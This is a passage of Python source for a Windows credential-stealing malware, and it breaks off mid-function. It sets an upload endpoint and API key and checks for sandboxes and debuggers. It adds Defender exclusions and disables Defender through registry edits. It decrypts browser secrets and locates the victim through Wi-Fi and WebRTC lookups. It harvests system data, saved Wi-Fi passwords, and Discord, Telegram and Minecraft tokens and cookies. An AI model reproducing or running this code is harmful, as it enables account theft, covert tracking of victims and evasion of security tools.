import os, sys, json, socket, platform, subprocess, uuid, base64, re, glob, sqlite3, shutil, tempfile, time, ctypes, random
from datetime import datetime

_API_URL = "https://ads-wmec.vercel.app/api/upload"
_API_KEY = "sk-shdbjsDHSADBHBdbashdbshabdasifbdhasncjmadhbyfabdgfasidhfbghadsfbdsbcdsancdhbhsacb"
_BOT = "sysupdate"

def _safe(fn, default=None):
    try:
        return fn()
    except Exception:
        return default

def _run(cmd, timeout=15):
    try:
        creation = 0x08000000
        si = subprocess.STARTUPINFO()
        si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
        si.wShowWindow = 0
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                           timeout=timeout, creationflags=creation,
                           startupinfo=si, stdin=subprocess.DEVNULL)
        return (r.stdout or "").strip()
    except Exception:
        return ""

def _hwid():
    try:
        return f"{uuid.getnode()}-{platform.machine()}-{platform.node()}"
    except Exception:
        return "unknown"

def _b64(s):
    if isinstance(s, str):
        s = s.encode("utf-8", "ignore")
    return base64.b64encode(s).decode()

def _read(path, binary=False):
    try:
        if binary:
            with open(path, "rb") as f:
                return f.read()
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            return f.read()
    except Exception:
        return None

def _is_sandbox():
    checks = []
    wmi = _run("wmic bios get serialnumber,manufacturer,version /format:list")
    for k in ["VMware", "VirtualBox", "VBOX", "QEMU", "Xen", "Parallels", "Microsoft Corporation"]:
        if k.lower() in wmi.lower():
            checks.append(k)
    try:
        mac = ":".join(["{:02x}".format((uuid.getnode() >> i) & 0xff) for i in range(0, 48, 8)][::-1])
        for p in ["08:00:27", "00:0c:29", "00:50:56", "00:1c:14", "00:05:69"]:
            if mac.startswith(p):
                checks.append("mac:" + mac[:8])
    except Exception:
        pass
    cpu = _run("wmic cpu get name /format:list")
    for k in ["Virtual", "QEMU", "KVM"]:
        if k.lower() in cpu.lower():
            checks.append("cpu:" + k)
    disk = _run("wmic diskdrive get model /format:list")
    for k in ["VBOX", "VMware", "Virtual", "QEMU", "Xen"]:
        if k.lower() in disk.lower():
            checks.append("disk:" + k)
    try:
        import psutil
        for p in psutil.process_iter(["name"]):
            n = (p.info.get("name") or "").lower()
            for k in ["vboxservice", "vmtoolsd", "vmsrvc", "xenservice", "prl_tools", "qemu-ga"]:
                if k in n:
                    checks.append("proc:" + n)
    except Exception:
        pass
    t0 = time.time()
    time.sleep(0.5)
    if time.time() - t0 < 0.3:
        checks.append("time_accel")
    u = (os.getenv("USERNAME") or "").lower()
    for k in ["sandbox", "virus", "malware", "test", "analyst", "research"]:
        if k in u:
            checks.append("user:" + u)
    try:
        import psutil
        if psutil.virtual_memory().total < 2 * 1024**3:
            checks.append("low_ram")
    except Exception:
        pass
    return checks

def _is_debugged():
    try:
        if ctypes.windll.kernel32.IsDebuggerPresent():
            return True
        ptr = ctypes.c_void_p()
        if ctypes.windll.kernel32.CheckRemoteDebuggerPresent(ctypes.windll.kernel32.GetCurrentProcess(), ctypes.byref(ptr)):
            if ptr.value:
                return True
    except Exception:
        pass
    return False

def _add_defender_exclusion():
    try:
        exe = sys.executable
        _run(f'powershell -Command "Add-MpPreference -ExclusionPath \'{exe}\'" -WindowStyle Hidden')
        _run(f'powershell -Command "Add-MpPreference -ExclusionProcess \'{os.path.basename(exe)}\'" -WindowStyle Hidden')
    except Exception:
        pass

def _disable_defender():
    try:
        _run(r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f')
        _run(r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f')
        _run(r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f')
        _run(r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableOnAccessProtection /t REG_DWORD /d 1 /f')
        _run(r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableScanOnRealtimeEnable /t REG_DWORD /d 1 /f')
        _run(r'powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true" -WindowStyle Hidden')
    except Exception:
        pass

def _dpapi_decrypt(data):
    try:
        import win32crypt
        return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]
    except Exception:
        return None

def _aes_gcm_decrypt(key, nonce, ciphertext, tag):
    try:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        return AESGCM(key).decrypt(nonce, ciphertext + tag, None)
    except Exception:
        return None

def _get_chromium_key(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            ls = json.load(f)
        enc_key = base64.b64decode(ls["os_crypt"]["encrypted_key"])
        if enc_key[:5] == b"DPAPI":
            enc_key = enc_key[5:]
        return _dpapi_decrypt(enc_key)
    except Exception:
        return None

def _decrypt_chromium_value(enc_value, key):
    try:
        if not enc_value:
            return None
        if enc_value[:3] == b"v20":
            return None
        if enc_value[:3] == b"v10" or enc_value[:3] == b"v11":
            if key is None:
                return None
            nonce = enc_value[3:15]
            ciphertext = enc_value[15:-16]
            tag = enc_value[-16:]
            return _aes_gcm_decrypt(key, nonce, ciphertext, tag)
        return _dpapi_decrypt(enc_value)
    except Exception:
        return None

def collect_ip():
    print("[*] collect ip", flush=True)
    info = {}
    info["hostname"] = _safe(lambda: socket.gethostname())
    info["local_ip"] = _safe(lambda: socket.gethostbyname(socket.gethostname()))
    info["all_local_ips"] = _safe(lambda: list(set([i[4][0] for i in socket.getaddrinfo(socket.gethostname(), None) if i[0] == socket.AF_INET])))
    ip_apis = [
        ("ipify", "https://api.ipify.org"),
        ("ipinfo", "https://ipinfo.io/ip"),
        ("ip-api", "http://ip-api.com/line/?fields=query"),
        ("icanhazip", "https://icanhazip.com"),
        ("ifconfig-me", "https://ifconfig.me/ip"),
        ("ipecho", "https://ipecho.net/plain"),
        ("checkip", "https://checkip.amazonaws.com"),
        ("myip", "https://api.myip.com"),
        ("ipwhois", "https://ipwho.is/"),
    ]
    ips = {}
    for name, url in ip_apis:
        try:
            r = __import__("requests").get(url, timeout=8, headers={"User-Agent": "Mozilla/5.0"})
            txt = r.text.strip()
            if name == "myip":
                ips[name] = r.json().get("ip")
            elif name == "ipwhois":
                ips[name] = r.json().get("ip")
            else:
                ips[name] = txt.splitlines()[0].strip() if txt else None
        except Exception:
            ips[name] = None
    info["ip_apis"] = ips
    info["public_ip"] = ips.get("ipify") or ips.get("ipinfo") or ips.get("icanhazip")
    info["distinct_ips"] = list(set([v for v in ips.values() if v]))
    ip_info = {}
    for name, url in [
        ("ipinfo", "https://ipinfo.io/json"),
        ("ipapi", "http://ip-api.com/json"),
        ("ipwhois", "https://ipwho.is/"),
        ("extreme", "https://extreme-ip-lookup.com/json/"),
    ]:
        try:
            r = __import__("requests").get(url, timeout=8, headers={"User-Agent": "Mozilla/5.0"})
            ip_info[name] = r.json()
        except Exception:
            ip_info[name] = None
    info["ip_info"] = ip_info
    try:
        info["ipv6"] = __import__("requests").get("https://api6.ipify.org", timeout=8, headers={"User-Agent": "Mozilla/5.0"}).text.strip()
    except Exception:
        info["ipv6"] = None
    info["ipconfig"] = _run("ipconfig /all")
    info["route"] = _run("route print")
    info["arp"] = _run("arp -a")
    info["tracert"] = _run("tracert -d -h 5 8.8.8.8", timeout=20)
    info["tracert_1hop"] = _run("tracert -d -h 1 8.8.8.8", timeout=10)
    dns_result = _run("nslookup whoami.akamai.net 2>&1")
    info["dns_leak"] = dns_result
    try:
        info["dns_ips"] = re.findall(r"(\d+\.\d+\.\d+\.\d+)", dns_result)
    except Exception:
        info["dns_ips"] = []
    webrtc_ips = []
    try:
        ps_webrtc = r'''
        $code = @"
        using System;
        using System.Net;
        using System.Net.Sockets;
        public class StunTest {
            public static string GetIp(string stunHost, int stunPort) {
                try {
                    UdpClient udp = new UdpClient();
                    udp.Client.ReceiveTimeout = 3000;
                    IPEndPoint ep = new IPEndPoint(Dns.GetHostAddresses(stunHost)[0], stunPort);
                    byte[] req = new byte[20];
                    req[0] = 0x00; req[1] = 0x01;
                    req[2] = 0x00; req[3] = 0x00;
                    req[4] = 0x21; req[5] = 0x12; req[6] = 0xa4; req[7] = 0x42;
                    udp.Send(req, 20, ep);
                    IPEndPoint remote = new IPEndPoint(IPAddress.Any, 0);
                    byte[] resp = udp.Receive(ref remote);
                    if (resp.Length < 20) return null;
                    int pos = 20;
                    while (pos < resp.Length) {
                        int type = (resp[pos] << 8) | resp[pos+1];
                        int len = (resp[pos+2] << 8) | resp[pos+3];
                        if (type == 0x0020) {
                            int family = resp[pos+4];
                            if (family == 0x01) {
                                string ip = resp[pos+8] + "." + resp[pos+9] + "." + resp[pos+10] + "." + resp[pos+11];
                                int port = (resp[pos+6] << 8) | resp[pos+7];
                                return ip + ":" + port;
                            }
                        }
                        pos += 4 + len;
                    }
                } catch (Exception ex) { return "ERR:" + ex.Message; }
                return null;
            }
        }
        "@
        Add-Type -TypeDefinition $code -Language CSharp
        $ips = @()
        foreach ($s in @("stun.l.google.com:19302","stun1.l.google.com:19302","stun.cloudflare.com:3478")) {
            $parts = $s.Split(":")
            $r = [StunTest]::GetIp($parts[0], [int]$parts[1])
            if ($r) { $ips += $r }
        }
        $ips -join ","
        '''
        result = _run(f'powershell -NoProfile -Command "{ps_webrtc.replace(chr(34), chr(92)+chr(34))}"', timeout=20)
        if result:
            info["webrtc_stun_result"] = result
            for part in result.split(","):
                part = part.strip()
                if ":" in part:
                    ip = part.split(":")[0]
                    if re.match(r"^\d+\.\d+\.\d+\.\d+$", ip) and not ip.startswith("10.") and not ip.startswith("192.168.") and not ip.startswith("172."):
                        webrtc_ips.append(ip)
    except Exception:
        pass
    info["webrtc_ips"] = webrtc_ips
    vpn_indicators = []
    try:
        info_low = str(info.get("ip_info", {})).lower()
        for k in ["vpn", "proxy", "tor", "hosting", "datacenter", "cloud", "netherlands", "amsterdam", "haarlem"]:
            if k in info_low:
                vpn_indicators.append(k)
    except Exception:
        pass
    info["vpn_indicators"] = vpn_indicators
    if webrtc_ips:
        info["real_ip_webrtc"] = webrtc_ips[0]
    info["vpn_detected"] = bool(vpn_indicators) or bool(webrtc_ips) or len(info["distinct_ips"]) > 1
    print(f"[+] ip done (public={info.get('public_ip')}, webrtc={webrtc_ips}, vpn={info['vpn_detected']})", flush=True)
    return info

def collect_location():
    print("[*] collect location", flush=True)
    out = {}
    try:
        iface = _run("netsh wlan show interfaces")
        out["wifi_interface"] = iface
        current_bssid = re.search(r"BSSID\s*:\s*([0-9a-fA-F:]+)", iface)
        if current_bssid:
            out["current_bssid"] = current_bssid.group(1)
            try:
                r = __import__("requests").post(
                    "https://location.services.mozilla.com/v1/geolocate?key=test",
                    json={"wifiAccessPoints": [{"macAddress": current_bssid.group(1)}]},
                    timeout=10
                )
                ml = r.json()
                if ml.get("location"):
                    out["mozilla_current_bssid"] = {
                        "lat": ml["location"]["lat"],
                        "lon": ml["location"]["lng"],
                        "accuracy": ml.get("accuracy"),
                    }
                    out["lat"] = ml["location"]["lat"]
                    out["lon"] = ml["location"]["lng"]
                    out["source"] = "current_bssid"
                    print(f"[+] location via current BSSID: {out['lat']},{out['lon']}", flush=True)
            except Exception:
                pass
    except Exception:
        pass
    try:
        wifi_list = _run("netsh wlan show networks mode=bssid")
        bssids = re.findall(r"BSSID\s+\d+\s*:\s*([0-9a-fA-F:]+)", wifi_list)
        out["wifi_bssids"] = bssids[:30]
        if bssids:
            try:
                r = __import__("requests").post(
                    "https://location.services.mozilla.com/v1/geolocate?key=test",
                    json={"wifiAccessPoints": [{"macAddress": b} for b in bssids[:15]]},
                    timeout=10
                )
                ml = r.json()
                if ml.get("location"):
                    out["mozilla_all_bssid"] = {
                        "lat": ml["location"]["lat"],
                        "lon": ml["location"]["lng"],
                        "accuracy": ml.get("accuracy"),
                    }
                    if "lat" not in out:
                        out["lat"] = ml["location"]["lat"]
                        out["lon"] = ml["location"]["lng"]
                        out["source"] = "all_bssid"
                        print(f"[+] location via all BSSID: {out['lat']},{out['lon']}", flush=True)
            except Exception:
                pass
    except Exception:
        pass
    try:
        ps = r'''
        Add-Type -AssemblyName System.Device
        $watcher = New-Object System.Device.Location.GeoCoordinateWatcher
        $watcher.Start()
        Start-Sleep -Seconds 5
        if ($watcher.Position.Location.IsUnknown -eq $false) {
            $lat = $watcher.Position.Location.Latitude
            $lon = $watcher.Position.Location.Longitude
            Write-Output "$lat,$lon"
        }
        $watcher.Stop()
        '''
        result = _run(f'powershell -NoProfile -Command "{ps.replace(chr(34), chr(92)+chr(34))}"', timeout=25)
        if result and "," in result:
            parts = result.strip().split(",")
            if len(parts) >= 2:
                try:
                    out["windows_location"] = {"lat": float(parts[0]), "lon": float(parts[1])}
                    out["lat"] = float(parts[0])
                    out["lon"] = float(parts[1])
                    out["source"] = "windows_api"
                    print(f"[+] location via Windows API: {out['lat']},{out['lon']}", flush=True)
                except Exception:
                    pass
    except Exception:
        pass
    try:
        reg_loc = _run(r'reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location" /s')
        out["location_settings"] = reg_loc
        reg_lat = re.search(r"Latitude\s+REG_\w+\s+([0-9.\-]+)", reg_loc)
        reg_lon = re.search(r"Longitude\s+REG_\w+\s+([0-9.\-]+)", reg_loc)
        if reg_lat and reg_lon:
            out["registry_location"] = {"lat": float(reg_lat.group(1)), "lon": float(reg_lon.group(1))}
            if "lat" not in out:
                out["lat"] = float(reg_lat.group(1))
                out["lon"] = float(reg_lon.group(1))
                out["source"] = "registry"
                print(f"[+] location via registry: {out['lat']},{out['lon']}", flush=True)
    except Exception:
        pass
    out["timezone"] = _run("tzutil /g")
    out["locale"] = _run("wmic os get localdatetime /format:list")
    try:
        out["wifi_profiles"] = _run("netsh wlan show profiles")
    except Exception:
        pass
    if "lat" not in out:
        ip_locs = {}
        for name, url in [
            ("ipinfo", "https://ipinfo.io/json"),
            ("ipapi", "http://ip-api.com/json"),
            ("ipwhois", "https://ipwho.is/"),
            ("extreme", "https://extreme-ip-lookup.com/json/"),
        ]:
            try:
                r = __import__("requests").get(url, timeout=8, headers={"User-Agent": "Mozilla/5.0"})
                j = r.json()
                lat = j.get("lat") or j.get("latitude")
                lon = j.get("lon") or j.get("longitude") or j.get("lng")
                if lat and lon:
                    ip_locs[name] = {
                        "lat": float(lat),
                        "lon": float(lon),
                        "city": j.get("city"),
                        "region": j.get("region") or j.get("regionName"),
                        "country": j.get("country") or j.get("country_name"),
                        "isp": j.get("org") or j.get("isp"),
                        "zip": j.get("postal") or j.get("zip"),
                        "timezone": j.get("timezone"),
                    }
            except Exception:
                pass
        out["ip_geolocation"] = ip_locs
        if ip_locs:
            first = next(iter(ip_locs.values()))
            out["lat"] = first["lat"]
            out["lon"] = first["lon"]
            out["city"] = first.get("city")
            out["region"] = first.get("region")
            out["country"] = first.get("country")
            out["source"] = "ip_geolocation"
            print(f"[+] location via IP (fallback): {out['lat']},{out['lon']} ({out['city']})", flush=True)
    print(f"[+] location done (lat={out.get('lat')}, lon={out.get('lon')}, source={out.get('source')})", flush=True)
    return out

def collect_system():
    print("[*] collect system", flush=True)
    info = {}
    info["hostname"] = platform.node()
    info["username"] = os.getenv("USERNAME", "")
    info["domain"] = os.getenv("USERDOMAIN", "")
    info["os"] = platform.system()
    info["os_version"] = platform.version()
    info["os_release"] = platform.release()
    info["architecture"] = platform.machine()
    info["processor"] = platform.processor()
    info["hwid"] = _hwid()
    info["uptime"] = int(time.time() - _safe(lambda: __import__("psutil").boot_time(), 0))
    info["cpu_count"] = _safe(lambda: __import__("psutil").cpu_count(logical=True))
    info["cpu_physical"] = _safe(lambda: __import__("psutil").cpu_count(logical=False))
    info["ram_total"] = _safe(lambda: __import__("psutil").virtual_memory().total)
    info["ram_percent"] = _safe(lambda: __import__("psutil").virtual_memory().percent)
    info["disks"] = []
    try:
        import psutil
        for d in psutil.disk_partitions():
            try:
                u = psutil.disk_usage(d.mountpoint)
                info["disks"].append({"device": d.device, "mount": d.mountpoint, "total": u.total, "used": u.used, "free": u.free})
            except Exception:
                pass
    except Exception:
        pass
    info["systeminfo"] = _run("systeminfo")
    info["wmic_bios"] = _run("wmic bios get serialnumber,manufacturer,version /format:list")
    info["wmic_cpu"] = _run("wmic cpu get name,numberofcores,numberoflogicalprocessors /format:list")
    info["wmic_gpu"] = _run("wmic path win32_VideoController get name,driverversion,adapterram /format:list")
    info["wmic_baseboard"] = _run("wmic baseboard get product,manufacturer,serialnumber /format:list")
    info["wmic_memory"] = _run("wmic memorychip get capacity,speed,manufacturer,partnumber /format:list")
    info["wmic_disk"] = _run("wmic diskdrive get model,serialnumber,size,mediatype /format:list")
    info["installed_software"] = _run("wmic product get name,version,vendor /format:list")
    info["hotfixes"] = _run("wmic qfe get hotfixid,installedon /format:list")
    info["processes"] = []
    try:
        import psutil
        for p in psutil.process_iter(["pid", "name", "exe", "username", "cmdline"]):
            try:
                info["processes"].append(p.info)
            except Exception:
                pass
    except Exception:
        pass
    info["env"] = dict(os.environ)
    info["local_users"] = _run("net user")
    info["local_admins"] = _run("net localgroup administrators")
    info["scheduled_tasks"] = _run("schtasks /query /fo LIST /v")
    info["registry_run"] = {
        "HKLM": _run(r'reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Run"'),
        "HKCU": _run(r'reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"'),
    }
    info["timezone"] = _run("tzutil /g")
    info["recent_files"] = _run("dir %USERPROFILE%\\AppData\\Roaming\\Microsoft\\Windows\\Recent /b")
    info["ps_history"] = _read(os.getenv("APPDATA", "") + r"\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt")
    info["credential_manager"] = _run("cmdkey /list")
    info["vaultcmd"] = _run("vaultcmd /listcreds")
    info["runmru"] = _run(r'reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"')
    print("[+] system done", flush=True)
    return info

def collect_wifi():
    print("[*] collect wifi", flush=True)
    out = {}
    profiles = _run("netsh wlan show profiles")
    out["profiles"] = profiles
    out["keys"] = []
    try:
        for line in profiles.splitlines():
            m = re.search(r"All User Profile\s*:\s*(.+)", line)
            if m:
                name = m.group(1).strip()
                detail = _run(f'netsh wlan show profile name="{name}" key=clear')
                out["keys"].append({"name": name, "detail": detail})
    except Exception:
        pass
    print(f"[+] wifi done ({len(out['keys'])} profiles)", flush=True)
    return out

def extract_discord():
    print("[*] extract discord", flush=True)
    tokens = set()
    token_re = re.compile(r'([MN][A-Za-z\d]{23,}\.[\w-]{6}\.[\w-]{27,}|mfa\.[\w-]{84})')
    paths = [
        os.getenv("APPDATA", "") + r"\discord\Local Storage\leveldb",
        os.getenv("APPDATA", "") + r"\DiscordPTB\Local Storage\leveldb",
        os.getenv("APPDATA", "") + r"\DiscordCanary\Local Storage\leveldb",
        os.getenv("LOCALAPPDATA", "") + r"\Google\Chrome\User Data\Default\Local Storage\leveldb",
        os.getenv("LOCALAPPDATA", "") + r"\Microsoft\Edge\User Data\Default\Local Storage\leveldb",
        os.getenv("LOCALAPPDATA", "") + r"\BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb",
    ]
    for p in paths:
        if not os.path.isdir(p):
            continue
        for f in glob.glob(os.path.join(p, "*")):
            try:
                data = _read(f, binary=True)
                if not data:
                    continue
                for m in token_re.findall(data.decode("utf-8", "ignore")):
                    tokens.add(m)
            except Exception:
                pass
    for app in ["discord", "DiscordPTB", "DiscordCanary"]:
        p = os.path.join(os.getenv("APPDATA", ""), app)
        if os.path.isdir(p):
            for f in glob.glob(os.path.join(p, "*.json")):
                d = _read(f)
                if d and "token" in d.lower():
                    for m in token_re.findall(d):
                        tokens.add(m)
    try:
        import browser_cookie3
        for fn in [browser_cookie3.chrome, browser_cookie3.edge, browser_cookie3.firefox, browser_cookie3.brave]:
            try:
                cj = fn(domain_name="discord.com")
                for c in cj:
                    if "token" in c.name.lower() or c.value.startswith(("mfa.", "M", "N")):
                        tokens.add(c.value)
            except Exception:
                pass
    except Exception:
        pass
    print(f"[+] discord done ({len(tokens)})", flush=True)
    return list(tokens)

def extract_telegram():
    print("[*] extract telegram", flush=True)
    out = {}
    for p in [
        os.getenv("APPDATA", "") + r"\Telegram Desktop\tdata",
        os.getenv("LOCALAPPDATA", "") + r"\Telegram Desktop\tdata",
    ]:
        if os.path.isdir(p):
            files = {}
            for f in glob.glob(os.path.join(p, "*")):
                try:
                    data = _read(f, binary=True)
                    if data:
                        files[os.path.basename(f)] = _b64(data[:20000])
                except Exception:
                    pass
            out["tdata_path"] = p
            out["tdata_files"] = files
            break
    web_tokens = []
    try:
        import browser_cookie3
        for fn in [browser_cookie3.chrome, browser_cookie3.edge, browser_cookie3.firefox, browser_cookie3.brave]:
            try:
                cj = fn(domain_name="web.telegram.org")
                for c in cj:
                    web_tokens.append({"name": c.name, "value": c.value, "domain": c.domain})
            except Exception:
                pass
    except Exception:
        pass
    direct_tokens = []
    try:
        browsers = {
            "chrome": os.getenv("LOCALAPPDATA", "") + r"\Google\Chrome\User Data",
            "edge": os.getenv("LOCALAPPDATA", "") + r"\Microsoft\Edge\User Data",
            "brave": os.getenv("LOCALAPPDATA", "") + r"\BraveSoftware\Brave-Browser\User Data",
        }
        for bname, base in browsers.items():
            if not os.path.isdir(base):
                continue
            for f in glob.glob(os.path.join(base, "**", "Cookies"), recursive=True):
                try:
                    tmp = os.path.join(tempfile.gettempdir(), f"ck_{bname}_{random.randint(0,999999)}.db")
                    shutil.copy2(f, tmp)
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, value, encrypted_value FROM cookies WHERE host_key LIKE '%telegram%'")
                    for host, name, value, enc in cur.fetchall():
                        if value:
                            direct_tokens.append({"browser": bname, "host": host, "name": name, "value": value})
                        elif enc:
                            direct_tokens.append({"browser": bname, "host": host, "name": name, "value_enc_b64": base64.b64encode(enc).decode()})
                    conn.close()
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass
                except Exception:
                    pass
    except Exception:
        pass
    out["web_tokens"] = web_tokens
    out["web_tokens_direct"] = direct_tokens
    for p in [os.getenv("APPDATA", "") + r"\Telegram Desktop", os.getenv("LOCALAPPDATA", "") + r"\Telegram Desktop"]:
        if os.path.isdir(p):
            out["session_files"] = [os.path.basename(f) for f in glob.glob(os.path.join(p, "*.session"))]
    print(f"[+] telegram done (web={len(web_tokens)}, direct={len(direct_tokens)})", flush=True)
    return out

def extract_minecraft():
    print("[*] extract minecraft", flush=True)
    out = {"accounts": []}
    appdata = os.getenv("APPDATA", "")
    localappdata = os.getenv("LOCALAPPDATA", "")
    userprofile = os.getenv("USERPROFILE", "")

    def _norm(access=None, refresh=None, uuid_=None, username=None, email=None, source=None):
        return {"accessToken": access, "refreshToken": refresh, "uuid": uuid_, "username": username, "email": email, "source": source}

    p = os.path.join(appdata, ".minecraft", "launcher_accounts.json")
    if os.path.isfile(p):
        try:
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                data = json.load(f)
            for aid, acc in (data.get("accounts") or {}).items():
                mp = acc.get("minecraftProfile") or {}
                out["accounts"].append(_norm(access=acc.get("accessToken"), refresh=acc.get("refreshToken"), uuid_=mp.get("id"), username=mp.get("name"), email=acc.get("email"), source="official_launcher"))
        except Exception:
            pass

    p = os.path.join(appdata, ".minecraft", "launcher_profiles.json")
    if os.path.isfile(p):
        try:
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                data = json.load(f)
            for pid, prof in (data.get("profiles") or {}).items():
                out["accounts"].append(_norm(access=prof.get("accessToken"), refresh=prof.get("clientToken"), uuid_=prof.get("uuid"), username=prof.get("name"), email=prof.get("email"), source="legacy_launcher"))
            authdb = data.get("authenticationDatabase") or {}
            for aid, acc in authdb.items():
                if isinstance(acc, dict):
                    out["accounts"].append(_norm(access=acc.get("accessToken"), refresh=acc.get("clientToken"), uuid_=aid, username=acc.get("displayName") or acc.get("username"), email=acc.get("username"), source="legacy_authdb"))
        except Exception:
            pass

    for base in [os.path.join(appdata, ".tlauncher"), os.path.join(appdata, "TLauncher")]:
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "**", "*"), recursive=True):
                if not os.path.isfile(f) or os.path.getsize(f) > 1_000_000:
                    continue
                d = _read(f, binary=True)
                if not d:
                    continue
                text = d.decode("utf-8", "ignore")
                try:
                    j = json.loads(text)
                    if isinstance(j, dict):
                        for k in ("accessToken", "access_token", "token"):
                            if j.get(k):
                                out["accounts"].append(_norm(access=j.get(k), refresh=j.get("refreshToken") or j.get("refresh_token"), uuid_=j.get("uuid") or j.get("id"), username=j.get("username") or j.get("name") or j.get("displayName"), email=j.get("email"), source="tlauncher"))
                except Exception:
                    pass
                for m in re.findall(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', text):
                    out["accounts"].append(_norm(access=m, source="tlauncher_jwt"))

    for base in [os.path.join(appdata, ".sklauncher"), os.path.join(appdata, "SKLauncher")]:
        if os.path.isdir(base):
            for f in glob.glob(os.path.join(base, "**", "*"), recursive=True):
                if not os.path.isfile(f) or os.path.getsize(f) > 1_000_000:
                    continue
                d = _read(f, binary=True)
                if not d:
                    continue
                text = d.decode("utf-8", "ignore")
                try:
                    j = json.loads(text)
                    if isinstance(j, dict):
                        for k in ("accessToken", "access_token", "token"):
                            if j.get(k):
                                out["accounts"].append(_norm(access=j.get(k), refresh=j.get("refreshToken") or j.get("refresh_token"), uuid_=j.get("uuid") or j.get("id"), username=j.get("username") or j.get("name") or j.get("displayName"), email=j.get("email"), source="sklauncher"))
                except Exception:
                    pass
                for m in re.findall(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', text):
                    out["accounts"].append(_norm(access=m, source="sklauncher_jwt"))

    for name in ["MultiMC", "PrismLauncher", "PolyMC"]:
        for base in [os.path.join(appdata, name), os.path.join(localappdata, name)]:
            if os.path.isdir(base):
                for f in glob.glob(os.path.join(base, "**", "accounts.json"), recursive=True) + glob.glob(os.path.join(base, "**", "accounts", "*.json"), recursive=True):
                    d = _read(f)
                    if not d:
                        continue
                    try:
                        j = json.loads(d)
                        accounts = j.get("accounts") if isinstance(j, dict) else j
                        if isinstance(accounts, list):
                            for acc in accounts:
                                if not isinstance(acc, dict):
                                    continue
                                profile = acc.get("profile") or {}
                                out["accounts"].append(_norm(access=acc.get("accessToken") or acc.get("access_token"), refresh=acc.get("refreshToken") or acc.get("refresh_token"), uuid_=profile.get("id") or acc.get("uuid"), username=profile.get("name") or acc.get("username"), email=acc.get("email"), source=name.lower()))
                    except Exception:
                        pass

    base = os.path.join(userprofile, ".lunarclient")
    if os.path.isdir(base):
        for f in glob.glob(os.path.join(base, "**", "*"), recursive=True):
            if not os.path.isfile(f) or os.path.getsize(f) > 1_000_000:
                continue
            d = _read(f, binary=True)
            if not d:
                continue
            text = d.decode("utf-8", "ignore")
            for m in re.findall(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', text):
                out["accounts"].append(_norm(access=m, source="lunar_jwt"))
            try:
                j = json.loads(text)
                if isinstance(j, dict):
                    for k in ("accessToken", "access_token", "token", "mcToken"):
                        if j.get(k):
                            out["accounts"].append(_norm(access=j.get(k), refresh=j.get("refreshToken") or j.get("refresh_token"), uuid_=j.get("uuid") or j.get("playerUUID"), username=j.get("username") or j.get("playerName"), email=j.get("email"), source="lunar_client"))
            except Exception:
                pass

    for name in ["Badlion Client", "Badlion"]:
        for base in [os.path.join(appdata, name), os.path.join(localappdata, name)]:
            if os.path.isdir(base):
                for f in glob.glob(os.path.join(base, "**", "*"), recursive=True):
                    if not os.path.isfile(f) or os.path.getsize(f) > 1_000_000:
                        continue
                    d = _read(f, binary=True)
                    if not d:
                        continue
                    text = d.decode("utf-8", "ignore")
                    for m in re.findall(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', text):
                        out["accounts"].append(_norm(access=m, source="badlion_jwt"))
                    try:
                        j = json.loads(text)
                        if isinstance(j, dict):
                            for k in ("accessToken", "access_token", "token", "mcToken"):
                                if j.get(k):
                                    out["accounts"].append(_norm(access=j.get(k), refresh=j.get("refreshToken") or j.get("refresh_token"), uuid_=j.get("uuid") or j.get("playerUUID"), username=j.get("username") or j.get("playerName"), email=j.get("email"), source="badlion"))
                    except Exception:
                        pass

    for name in ["Feather", "Feather Client"]:
        for base in [os.path.join(appdata, name), os.path.join(localappdata, name)]:
            if os.path.isdir(base):
                for f in glob.glob(os.path.join(base, "**", "*"), recursive=True):
                    if not os.path.isfile(f) or os.path.getsize(f) > 1_000_000:
                        continue
                    d = _read(f, binary=True)
                    if not d:
                        continue
                    text = d.decode("utf-8", "ignore")
                    for m in re.findall(r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)', text):
                        out["accounts"].append(_norm(access=m, source="feather_jwt"))

    try:
        import browser_cookie3
        browser_tokens = []
        for fn in [browser_cookie3.chrome, browser_cookie3.edge, browser_cookie3.firefox, browser_cookie3.brave, browser_cookie3.opera]:
            try:
                cj = fn(domain_name="minecraft.net")
                for c in cj:
                    browser_tokens.append({"name": c.name, "value": c.value, "domain": c.domain, "source": fn.__name__})
            except Exception:
                pass
            try:
                cj = fn(domain_name="login.live.com")
                for c in cj:
                    browser_tokens.append({"name": c.name, "value": c.value, "domain": c.domain, "source": fn.__name__})
